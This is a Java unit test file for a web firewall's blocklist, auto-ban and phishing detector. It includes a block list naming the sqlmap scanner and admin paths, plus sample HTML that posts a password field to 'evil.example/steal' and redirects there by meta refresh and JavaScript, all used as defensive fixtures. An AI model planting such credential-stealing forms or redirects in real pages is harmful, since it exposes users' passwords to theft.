package com.openweb.owc.waf;

import static org.assertj.core.api.Assertions.assertThat;

import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;
import java.util.LinkedHashMap;
import java.util.List;
import java.util.Map;

import org.junit.jupiter.api.Test;
import org.junit.jupiter.api.io.TempDir;

import com.openweb.owc.core.config.ConfigNode;
import com.openweb.owc.core.config.JsonConfigManager;

class WafBlocklistAutoBanPhishingTest {

    @TempDir
    Path tempDir;

    private static WafRequestContext ctx(String path, String query, String ua, String host, String remote) {
        Map<String, List<String>> h = new LinkedHashMap<>();
        h.put("Host", List.of(host == null ? "example.test" : host));
        if (ua != null) {
            h.put("User-Agent", List.of(ua));
        }
        return WafRequestContext.forTest("GET", path, query, null, h, remote == null ? "1.2.3.4" : remote);
    }

    // ---------------- WafBlocklist ----------------

    @Test
    void blocklistMatchesIpDomainUaPathHash() throws Exception {
        Path file = tempDir.resolve("blocklist.json");
        String body = "malicious-payload";
        String hash = WafBlocklist.sha256(body.getBytes(StandardCharsets.UTF_8));
        Files.writeString(file, """
                { "source": "unit-test", "updatedAt": "2026-12-25T00:00:00Z",
                  "ips": ["203.0.113.0/24", "198.51.100.7"],
                  "domains": ["evil-phish.example"],
                  "userAgents": ["sqlmap", "BadBot"],
                  "paths": ["^/wp-admin", "^/secret/"],
                  "hashes": ["%s"] }
                """.formatted(hash));
        WafBlocklist bl = WafBlocklist.load(file);
        assertThat(bl.size()).isEqualTo(8);

        assertThat(bl.match(ctx("/", null, "Mozilla", "example.test", "203.0.113.9")).code()).isEqualTo("THREAT-IP");
        assertThat(bl.match(ctx("/", null, "Mozilla", "example.test", "198.51.100.7")).code()).isEqualTo("THREAT-IP");
        assertThat(bl.match(ctx("/", null, "Mozilla", "example.test", "1.2.3.4"))).isNull();

        assertThat(bl.match(ctx("/", null, "Mozilla", "evil-phish.example", "1.2.3.4")).code()).isEqualTo("THREAT-DOMAIN");
        assertThat(bl.match(ctx("/", null, "Mozilla", "a.evil-phish.example", "1.2.3.4")).code()).isEqualTo("THREAT-DOMAIN");
        assertThat(bl.match(ctx("/", null, "Mozilla", "good.example", "1.2.3.4"))).isNull();

        assertThat(bl.match(ctx("/", null, "sqlmap/1.0", "example.test", "1.2.3.4")).code()).isEqualTo("THREAT-UA");
        assertThat(bl.match(ctx("/", null, "Mozilla/5.0", "example.test", "1.2.3.4"))).isNull();

        assertThat(bl.match(ctx("/wp-admin/login", null, "Mozilla", "example.test", "1.2.3.4")).code()).isEqualTo("THREAT-PATH");
        assertThat(bl.match(ctx("/secret/x", null, "Mozilla", "example.test", "1.2.3.4")).code()).isEqualTo("THREAT-PATH");
        assertThat(bl.match(ctx("/", null, "Mozilla", "example.test", "1.2.3.4"))).isNull();

        WafRequestContext withBody = WafRequestContext.forTest("POST", "/x", null, body,
                Map.of("Host", List.of("example.test")), "1.2.3.4");
        assertThat(bl.match(withBody).code()).isEqualTo("THREAT-HASH");
    }

    @Test
    void blocklistMissingOrMalformedIsSafeAndWarns() {
        WafBlocklist missing = WafBlocklist.load(tempDir.resolve("nope.json"));
        assertThat(missing.size()).isZero();
        assertThat(missing.match(ctx("/", null, "Mozilla", "example.test", "1.2.3.4"))).isNull();
        assertThat(missing.warnings()).isNotEmpty();
    }

    // ---------------- AutoBan ----------------

    private static WafFeatureConfig.Autoban autoban(Path dir, String json) throws Exception {
        Path f = dir.resolve("cfg-" + System.nanoTime() + ".json");
        Files.writeString(f, "{\"waf\": {\"autoban\": " + json + "}}");
        ConfigNode root = JsonConfigManager.create(f).root();
        return WafFeatureConfig.from(root.child("waf"), dir).autoban;
    }

    @Test
    void autobanTriggersAfterThresholdAndExpires() throws Exception {
        AutoBan ab = new AutoBan(autoban(tempDir,
                "{\"enabled\": true, \"threshold\": 3, \"windowSeconds\": 60, \"banSeconds\": 1}"));
        assertThat(ab.isBanned("1.2.3.4")).isFalse();
        assertThat(ab.recordViolation("1.2.3.4")).isFalse();
        assertThat(ab.recordViolation("1.2.3.4")).isFalse();
        assertThat(ab.recordViolation("1.2.3.4")).isTrue(); // 达到阈值 → 封禁
        assertThat(ab.isBanned("1.2.3.4")).isTrue();
        assertThat(ab.isBanned("5.6.7.8")).isFalse();
        assertThat(ab.bannedCount()).isEqualTo(1);
        Thread.sleep(1200);
        assertThat(ab.isBanned("1.2.3.4")).isFalse();
    }

    // ---------------- PhishingDetector ----------------

    @Test
    void externalFormActionDetected() {
        String html = "<html><body><form method='post' action='https://evil.example/steal'>"
                + "<input name='password'></form></body></html>";
        List<PhishingDetector.Finding> fs = PhishingDetector.inspect(html, "example.test", List.of());
        assertThat(fs).extracting(PhishingDetector.Finding::code).contains("PHISHING-FORM-ACTION");
    }

    @Test
    void sameOriginOrAllowedDomainFormIsNotFlagged() {
        String same = "<html><body><form action='https://example.test/login'>x</form></body></html>";
        assertThat(PhishingDetector.inspect(same, "example.test", List.of())).isEmpty();
        String allowed = "<html><body><form action='https://sso.partner.example/login'>x</form></body></html>";
        assertThat(PhishingDetector.inspect(allowed, "example.test", List.of("partner.example"))).isEmpty();
        String relative = "<html><body><form action='/login'>x</form></body></html>";
        assertThat(PhishingDetector.inspect(relative, "example.test", List.of())).isEmpty();
    }

    @Test
    void metaRefreshAndJsRedirectExternalDetected() {
        String refresh = "<html><head><meta http-equiv=\"refresh\" content=\"0;url=https://evil.example/x\"></head></html>";
        assertThat(PhishingDetector.inspect(refresh, "example.test", List.of()))
                .extracting(PhishingDetector.Finding::code).contains("PHISHING-META-REFRESH");
        String js = "<html><script>window.location.href = 'https://evil.example/steal';</script></html>";
        assertThat(PhishingDetector.inspect(js, "example.test", List.of()))
                .extracting(PhishingDetector.Finding::code).contains("PHISHING-JS-REDIRECT");
        String jsOk = "<html><script>location.href='/home';</script></html>";
        assertThat(PhishingDetector.inspect(jsOk, "example.test", List.of())).isEmpty();
    }
}
